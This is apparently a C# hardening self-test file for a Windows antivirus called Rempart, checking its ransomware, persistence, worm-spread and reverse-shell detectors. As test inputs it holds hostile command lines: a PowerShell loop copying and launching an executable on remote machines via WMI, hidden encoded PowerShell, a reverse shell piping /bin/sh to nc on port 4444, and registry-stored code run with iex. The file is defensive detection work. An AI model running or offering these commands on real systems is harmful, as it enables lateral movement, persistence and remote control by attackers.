using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Containers;
using Rempart.Core.Models;
using Rempart.Core.Util;
using Rempart.Service.Shields;

namespace Rempart.Service.Cli;

/// <summary>Auto-test des défauts corrigés lors de l'audit complet (cache, propagation, persistance, rançongiciel, réglages).</summary>
internal static class HardeningTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        // Cache : un fichier modifié puis redaté doit être réanalysé.
        string file = Path.Combine(Path.GetTempPath(), "rempart-essai-" + Guid.NewGuid().ToString("N") + ".txt");
        try
        {
            File.WriteAllText(file, "contenu un");
            var date = new DateTime(2020, 1, 1, 0, 0, 0, DateTimeKind.Utc);
            File.SetLastWriteTimeUtc(file, date);
            bool first = FileStamp.TryGet(file, out var before);
            Thread.Sleep(20);
            File.WriteAllText(file, "contenu 2!");
            File.SetLastWriteTimeUtc(file, date);
            bool second = FileStamp.TryGet(file, out var after);
            truth("Cache : fichier remplacé, même taille et même date", first && second && before != after && before.Size == after.Size && before.LastWrite == after.LastWrite, "réanalysé");
        }
        finally
        {
            File.Delete(file);
        }

        // Propagation vers plusieurs machines : bloquée ; une copie simple vers un partage : notée.
        string spread = S("foreach ($m in $machines) { Copy-Item C:\\a.exe \"\\\\$m\\", "c$\\Windows\\Temp\\a.exe\"; Invoke-Wmi", "Method -ComputerName $m -Class Win32_", "Process -Name Create }");
        truth($"Ver : copie + lancement sur plusieurs machines ({ScriptTransfer.Analyze(spread)?.Score ?? 0})", ScriptTransfer.Analyze(spread) is { Score: >= 80 }, "bloqué");
        string single = S("Copy-Item C:\\a.txt \\\\SERVEUR\\", "c$\\Temp\\a.txt");
        truth($"Copie simple vers un partage ({ScriptTransfer.Analyze(single)?.Score ?? 0})", ScriptTransfer.Analyze(single) is { Score: < 50 }, "notée");

        // Commentaire magique : ne fait plus taire l'analyse.
        string magic = "Microsoft.PowerShell.Cmdlet" + "ization";
        truth("Script : un mot magique en commentaire ne suffit plus", !ScriptShield.IsGeneratedProxy($"# {magic}\nStart-" + "Process calc"), "analysé");

        // Chiffrement en place : en-tête disparu + contenu aléatoire.
        byte[] noise = new byte[4096];
        new Random(42).NextBytes(noise);
        byte[] png = noise.ToArray();
        new byte[] { 0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A }.CopyTo(png, 0);
        byte[] zip = noise.ToArray();
        new byte[] { 0x50, 0x4B, 0x03, 0x04 }.CopyTo(zip, 0);
        byte[] text = Encoding.UTF8.GetBytes(string.Concat(Enumerable.Repeat("Bonjour, voici une ligne de texte tout à fait ordinaire.\r\n", 40)));
        truth("Rançongiciel : photo détruite sur place", RansomwareShield.LooksDestroyed(".png", noise), "reconnue");
        truth("Rançongiciel : document détruit sur place", RansomwareShield.LooksDestroyed(".docx", noise), "reconnu");
        truth("Rançongiciel : texte détruit sur place", RansomwareShield.LooksDestroyed(".txt", noise), "reconnu");
        truth("Rançongiciel : vraie photo", !RansomwareShield.LooksDestroyed(".png", png), "intacte");
        truth("Rançongiciel : vrai document", !RansomwareShield.LooksDestroyed(".docx", zip), "intact");
        truth("Rançongiciel : vrai texte", !RansomwareShield.LooksDestroyed(".txt", text), "intact");
        truth("Rançongiciel : format inconnu", !RansomwareShield.LooksDestroyed(".xyz", noise), "jamais accusé");

        // Persistance : emplacements ajoutés.
        PersistenceVerdict Judge(PersistenceKind kind, string label, string name, string? data, string? old = null, string? expected = null, int score = 30) =>
            PersistenceAnalyzer.Evaluate(new PersistenceChange(kind, label, @"HKLM\SYSTEM\essai", name, data, old, expected, score), engine, options);

        truth("Service : chemin système normalisé", PersistenceAnalyzer.NormalizeServicePath(@"\SystemRoot\System32\drivers\x.sys")
            .EndsWith(@"\System32\drivers\x.sys", StringComparison.OrdinalIgnoreCase) && !PersistenceAnalyzer.NormalizeServicePath(@"\SystemRoot\System32\drivers\x.sys").StartsWith('\\'), "chemin complet");
        var svc = Judge(PersistenceKind.Service, "Service Windows", "Essai", Path.Combine(Environment.SystemDirectory, "svchost.exe") + " -k netsvcs", score: 10);
        truth($"Service ordinaire de Windows ({svc.Score})", svc.Score < options.SuspiciousThreshold, "aucune remarque");
        var shell = Judge(PersistenceKind.Service, "Service Windows", "Essai", S("cmd.exe /c power", "shell -w hidden -enc QQBBAEEA"), score: 30);
        truth($"Service qui lance un interpréteur caché ({shell.Score})", shell.Score >= options.SuspiciousThreshold, "suspect ou bloqué");
        var wmi = Judge(PersistenceKind.WmiConsumer, "Abonnement WMI", "Essai", S("power", "shell.exe -nop -w hidden -enc QQBBAEEA"), score: 50);
        truth($"Abonnement WMI avec commande cachée ({wmi.Score})", wmi.Score >= options.SuspiciousThreshold, "suspect ou bloqué");
        var packages = Judge(PersistenceKind.PackageList, "Modules de sécurité LSA", "Security Packages", "kerberos msv1_0 schannel wdigest tspkg pku2u", score: 60);
        truth($"Modules LSA de Windows ({packages.Score})", packages.Score < options.SuspiciousThreshold, "aucune remarque");

        // Persistance déguisée (vus sur de vrais virus au labo du 12/12) : nom d'un programme de Windows hors de sa place,
        // programme dans un dossier de Windows, extension trompeuse, tâche rangée parmi celles de Windows.
        string windows = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
        string x86 = Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86);
        truth("Déguisement : svchost.exe dans AppData", PersistenceAnalyzer.IsSystemNameMasquerade(@"C:\Users\essai\AppData\Local\Cache\svchost.exe"), "reconnu");
        truth("Déguisement : le vrai svchost.exe", !PersistenceAnalyzer.IsSystemNameMasquerade(Path.Combine(Environment.SystemDirectory, "svchost.exe")), "à sa place");
        truth("Déguisement : programme au nom ordinaire", !PersistenceAnalyzer.IsSystemNameMasquerade(@"C:\Users\essai\AppData\Local\Programs\Essai\essai.exe"), "non accusé");
        ScanResult Shell(string script, string name) => engine.ScanBuffer(Encoding.UTF8.GetBytes(script), name, options);
        truth("Shell inversé : écritures courantes", new[] { " 2>&1 | nc 192.0.2.10 4444", "\"", "'", ">& /dev/null", ";exit", "\n" }.All(end =>
            Shell(S("cat /tmp/f | /bi", "n/sh -i") + end, "essai.js").Findings.Any(f => f.RuleId == "BACKDOOR.REVSHELL.GENERIC")), "toujours reconnu");
        truth("Shell inversé : shell de connexion d'un éditeur de code", Shell(S("var j='exec /bi", "n/sh -ilc \"$1\" ;;';\n"), "moteur.cjs").Verdict == Verdict.Clean, "pas accusé");
        InstallerTests(truth);
        SelfInstallTests(truth);
        DisguiseTests(engine, truth);

        // Virus « sans fichier » (labo 18/12, #59) : le démarrage lance PowerShell par une variable inventée et lit son code dans le registre.
        var fileless = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", @"HKU\S-1-5-21-0-0-0-1001\Software\Microsoft\Windows\CurrentVersion\Run",
            S("%ESSAIX% -w 1 $c=(Get-Item", "Property -Path 'HKCU:\\SOFTWARE\\Essai\\').Valeur;%ESSAIX% ($c)"), score: 0);
        truth($"Démarrage : code lu dans le registre puis exécuté ({fileless.Score})", fileless.Score >= options.MaliciousThreshold, "bloqué");
        var install = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", @"HKU\S-1-5-21-0-0-0-1001\Software\Microsoft\Windows\CurrentVersion\Run",
            Path.Combine(Environment.SystemDirectory, "notepad.exe"), score: 0);
        truth($"Démarrage : programme ordinaire ({install.Score})", install.Score < options.SuspiciousThreshold, "aucune remarque");
        truth("Dossier de Windows : racine", PersistenceAnalyzer.IsWindowsFolder(Path.Combine(windows, "essai.exe")), "reconnu");
        truth("Dossier de Windows : Program Files\\Windows NT", PersistenceAnalyzer.IsWindowsFolder(Path.Combine(x86, "Windows NT", "essai.exe")), "reconnu");
        truth("Dossier de Windows : logiciel d'un éditeur", !PersistenceAnalyzer.IsWindowsFolder(Path.Combine(x86, "Essai", "essai.exe")), "non");
        truth("Dossier de Windows : Temp", !PersistenceAnalyzer.IsWindowsFolder(Path.Combine(windows, "Temp", "essai.exe")), "non (déjà « à risque »)");
        truth("Extension trompeuse : .tmp", PersistenceAnalyzer.IsDisguisedExtension(".tmp"), "reconnue");
        truth("Extension trompeuse : .exe, .dll, sans extension", !PersistenceAnalyzer.IsDisguisedExtension(".exe") &&
            !PersistenceAnalyzer.IsDisguisedExtension(".dll") && !PersistenceAnalyzer.IsDisguisedExtension(""), "non");
        string fakeProgram = Path.Combine(Path.GetTempPath(), $"rempart-essai-{Guid.NewGuid():N}.dat");
        try
        {
            File.WriteAllBytes(fakeProgram, new byte[] { (byte)'M', (byte)'Z', 0, 0 });
            truth("Programme rebaptisé .dat : en-tête reconnu", PersistenceAnalyzer.LooksLikeProgram(fakeProgram), "MZ");
            File.WriteAllText(fakeProgram, "texte");
            truth("Vrai fichier .dat", !PersistenceAnalyzer.LooksLikeProgram(fakeProgram), "pas un programme");
        }
        finally
        {
            File.Delete(fakeProgram);
        }

        var fakeTask = Judge(PersistenceKind.ScheduledTask, "Tâche planifiée (répétée, compte SYSTEM)", @"\Microsoft\Windows\.NET Framework\Essai",
            @"""C:\Users\Public\Music\essai\essai.exe""", score: 20);
        truth($"Tâche déguisée en tâche de Windows ({fakeTask.Score})", fakeTask.Score >= options.MaliciousThreshold, "bloquée");
        var realTask = Judge(PersistenceKind.ScheduledTask, "Tâche planifiée (répétée, compte SYSTEM)", @"\Microsoft\Windows\Essai",
            Path.Combine(Environment.SystemDirectory, "svchost.exe") + " -k netsvcs", score: 20);
        truth($"Tâche de Windows ordinaire ({realTask.Score})", realTask.Score < options.SuspiciousThreshold, "aucune remarque");

        // Téléchargements par script : réglage.
        var strict = new AppSettings { ScriptDownloads = TransferPolicy.Block };
        truth("Réglage : revenir à « Surveiller » affaiblit la protection", SelfDefense.Citadel.Weakens(strict, new AppSettings()), "code exigé");
    }

    /// <summary>Installateurs : programme honnête détourné par un fichier de données, programme suspect aussitôt lancé.</summary>
    private static void InstallerTests(Action<string, bool, string> truth)
    {
        var box = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "Outil.exe", "Petit07.cache", "notice.txt", "outil.dll" };
        truth("Installateur : outil lancé avec un fichier de données caché", Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier(
            "cmd /c start \"\" \"Outil.exe\" \"Petit07.cache\"", box) is { Program: "Outil.exe", Data: "Petit07.cache" } &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("\"C:\\Windows\\System32\\cmd.exe\" /c start Outil.exe Petit07.cache", box) is not null, "reconnu");
        truth("Installateur : logiciel lancé en fin d'installation", Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\"", box) is null &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\" \"notice.txt\"", box) is null &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\" \"--premier\"", box) is null, "pas accusé");
        var run = new[] { new Rempart.Core.Engine.Containers.ContainerCommand("Lancer", "x", "\"C:\\Program Files\\Essai\\outil_3.exe\"") };
        truth("Installateur : programme du paquet lancé aussitôt", Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "outil_3.exe") &&
            !Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "til_3.exe") && !Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "autre.exe"), "nom entier seulement");
        int held = ScanEngine.SignedScore(70, true);
        truth($"Installateur signé qui lance un programme suspect ({held})", held is >= 50 and < 80 && ScanEngine.SignedScore(100, true) < 80 && ScanEngine.SignedScore(100, false) < 50,
            "alerte, jamais la quarantaine ; sans ce lancement, la signature garde tout son poids");
    }

    /// <summary>Programme qui se recopie et s'inscrit au démarrage ; bibliothèques piégées près d'une copie d'un programme de Windows.</summary>
    /// <summary>Faux noms de Windows, faux sites de Microsoft, code lu dans le registre, variables inventées.</summary>
    private static void DisguiseTests(ScanEngine engine, Action<string, bool, string> truth)
    {
        const string agent = @"C:\Program Files\Application\islass.exe";
        var fake = CommandLineAnalyzer.Analyze(engine.Rules, agent, $"\"{agent}\" install -s https://agent.microsoftsigner.invalid -t 1", @"C:\Windows\System32\msiexec.exe");
        truth($"Agent déguisé : faux nom de Windows et faux site de Microsoft ({fake.Score})", fake.Score >= 80 && fake.Findings.Any(f => f.RuleId == "CMD.TYPOSQUAT") &&
            fake.Findings.Any(f => f.RuleId == "CMD.FAKEHOST"), "bloqué");
        truth("Sites de Microsoft", CommandLineAnalyzer.FakeMicrosoftSite("outil.exe --url https://login.microsoftonline.com/common") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe https://www.microsoft.com/fr-fr https://example.com/microsoft") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe -f C:\\x\\Microsoft.CSharp.dll") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe https://mise-a-jour.microsoft-support.invalid:8443/x") == "microsoft-support.invalid", "seul le faux est reconnu");
        truth("Code lu dans le registre", CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -w 1 $x=(gp HKCU:\\Software\\Essai).a;ie", "x $x")) &&
            !CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -NoProfile -Command \"(Get-Item", "Property 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion').ProductName\"")) &&
            !CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -Command \"$p=(Get-Item", "Property HKLM:\\SOFTWARE\\Essai).Dossier; Start-Process $p\"")), "exécuté : oui ; simplement lu : non");
        truth("Variable inventée dans le compte de l'utilisateur", PersistenceAnalyzer.ExpandUserVariables("%TORO% -w 1 %SystemRoot%", n => n == "TORO" ? "C:\\x\\p.exe" : null) == "C:\\x\\p.exe -w 1 %SystemRoot%" &&
            PersistenceAnalyzer.ExpandUserVariables("%INCONNUE% a", _ => null) == "%INCONNUE% a", "remplacée par sa valeur");
        truth("Installateur signé qui lance un programme déguisé", ScanEngine.SignedScore(120, true) == 60 && ScanEngine.SignedScore(120, false) <= 45, "alerte, jamais la quarantaine");
    }

    private static void SelfInstallTests(Action<string, bool, string> truth)
    {
        // Labo du 18/12 au soir : noms tirés au hasard, installateurs qui livrent leur interpréteur, prise de contrôle à distance.
        truth("Nom tiré au hasard", new[] { "xHD7n564", "wmj5id1y", "jjkosRHCgziz", "xve25vsxweoept7g1pjys8qi9f" }.All(NameShape.LooksRandom) &&
            !new[] { "postinstall", "Microsoft", "installer", "keyboard", "Qt5Quick", "node_modules", "Malwarebytes", "vcruntime140", "d41d8cd98f00b204e9800998ecf8427e", "helper" }.Any(NameShape.LooksRandom),
            "« xHD7n564 » oui, « postinstall » non");
        var parts = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "node.exe", "abc.js", "outil.exe" };
        truth("Installateur qui livre son interpréteur", InstallerLaunch.OwnInterpreter("node.exe \"abc.js\"", parts) is { Data: "abc.js" } &&
            InstallerLaunch.OwnInterpreter("node.exe \"ailleurs.js\"", parts) is null && InstallerLaunch.OwnInterpreter("outil.exe \"abc.js\"", parts) is null, "node.exe et son script, tous deux dans la boîte");
        ContainerCommand Start(string line) => new("clé Run", "", line);
        truth("Installateur qui inscrit un script au démarrage", InstallerLaunch.ScriptAtStartup([Start("\"C:\\Program Files\\Essai\\essai.exe\" --reduit")]) is null &&
            InstallerLaunch.ScriptAtStartup([Start("wscript.exe //B //Nologo \"C:\\x\\lance.vbs\" \"C:\\x\\helper.exe\"")]) is not null, "un script oui, un programme non");
        truth("Prise de contrôle à distance", RemoteControl.Unattended("\"C:\\x\\Client.exe\" \"?e=Access&y=Guest&h=203.0.113.7&p=443&s=1\"") is { Host: "203.0.113.7" } &&
            RemoteControl.Unattended("?h=203.0.113.7&amp;p=8041&amp;k=BgIA&amp;e=Access&amp;y=Guest") is not null && RemoteControl.Unattended("?e=Access&y=Guest&h=assistance.essai.invalid&p=443") is null &&
            RemoteControl.Unattended("?e=Access&y=Guest&h=192.168.1.4&p=443") is null && RemoteControl.Unattended("?e=Support&y=Guest&h=203.0.113.7&p=443") is null,
            "accès permanent vers une adresse IP publique seulement");
        const string dropped = @"C:\Users\essai\AppData\Local\xHD7n564\wmj5id1y\jjkosRHCgziz.vbs", ordinary = @"C:\Users\essai\AppData\Local\Essai\lance.vbs";
        truth("Script venu d'Internet inscrit au démarrage", PersistenceShield.ScriptClues(dropped, "postinstall.cmd", 1) is { Weight: >= 30 } && PersistenceShield.ScriptClues(dropped, null, 2) is { Weight: >= 30 } &&
            PersistenceShield.ScriptClues(dropped, null, 1) is { Weight: < 30 } && PersistenceShield.ScriptClues(ordinary, null, 1) is null, "deux indices pour l'annuler, un seul pour prévenir");

        const string wscript = @"C:\Windows\System32\wscript.exe", inDownloads = @"C:\Users\essai\Downloads\lance.vbs";
        truth("Programmes liés à un script malveillant", PersistenceShield.WorksWith(wscript, "wscript.exe //B \"" + dropped + "\"", dropped) &&
            PersistenceShield.WorksWith(@"C:\Users\essai\AppData\Local\xHD7n564\wmj5id1y\helper.exe", "helper.exe", dropped) &&
            !PersistenceShield.WorksWith(@"C:\Windows\System32\notepad.exe", "notepad.exe \"" + dropped + "\"", dropped) &&
            PersistenceShield.WorksWith(wscript, "wscript.exe \"" + inDownloads + "\"", inDownloads) &&
            !PersistenceShield.WorksWith(wscript, "wscript.exe \"C:\\Users\\essai\\Downloads\\autre.vbs\"", inDownloads) &&
            !PersistenceShield.WorksWith(@"C:\Users\essai\Downloads\jeu.exe", "jeu.exe", inDownloads), "son dossier, jamais les autres fichiers de Téléchargements");

        truth("Nom qui imite Windows", PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\windows.exe") &&
            PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\WindowsUpdate.exe") &&
            !PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\Essai\essai.exe"), "« windows.exe » oui, « essai.exe » non");
        string folder = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Rempart-Copie-" + Environment.ProcessId);
        try
        {
            Directory.CreateDirectory(folder);
            string first = Path.Combine(folder, "facture.exe"), copy = Path.Combine(folder, "windows.exe"), other = Path.Combine(folder, "autre.exe");
            File.WriteAllBytes(first, [1, 2, 3, 4]);
            File.WriteAllBytes(copy, [1, 2, 3, 4]);
            File.WriteAllBytes(other, [4, 3, 2, 1]);
            var tracker = new Core.ProcessTracker(new TrustVerifier());
            var launched = tracker.OnStart(910_001, 910_000, first, DateTime.UtcNow);
            string? Hash(string p) => Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(File.ReadAllBytes(p)));
            var now = DateTime.UtcNow;
            truth("Copie inscrite au démarrage : source retrouvée", PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => true, now) == launched, "même contenu, autre endroit");
            truth("Copie inscrite au démarrage : cas ordinaires", PersistenceShield.CopySource(other, 4, [launched], Hash, _ => true, now) is null &&
                PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => false, now) is null && PersistenceShield.CopySource(first, 4, [launched], Hash, _ => true, now) is null &&
                PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => true, now.AddHours(2)) is null, "autre contenu, pas venu d'Internet, pas une copie, ou trop ancien");

            string trap = Path.Combine(folder, "version.dll");
            File.WriteAllBytes(trap, [0]);
            File.WriteAllBytes(Path.Combine(folder, "essai-rempart.dll"), [0]);
            var found = ProcessShield.SideLoaded(folder, _ => TrustLevel.Unsigned);
            truth("Bibliothèque piégée près d'une copie de Windows", found.Count == 1 && found[0] == trap && ProcessShield.SideLoaded(folder, _ => TrustLevel.Signed).Count == 0,
                "seulement celle qui porte le nom d'une bibliothèque de System32, sans signature");
        }
        finally
        {
            try
            {
                Directory.Delete(folder, recursive: true);
            }
            catch (IOException)
            {
                // dossier d'essai, sans importance
            }
        }
    }
}
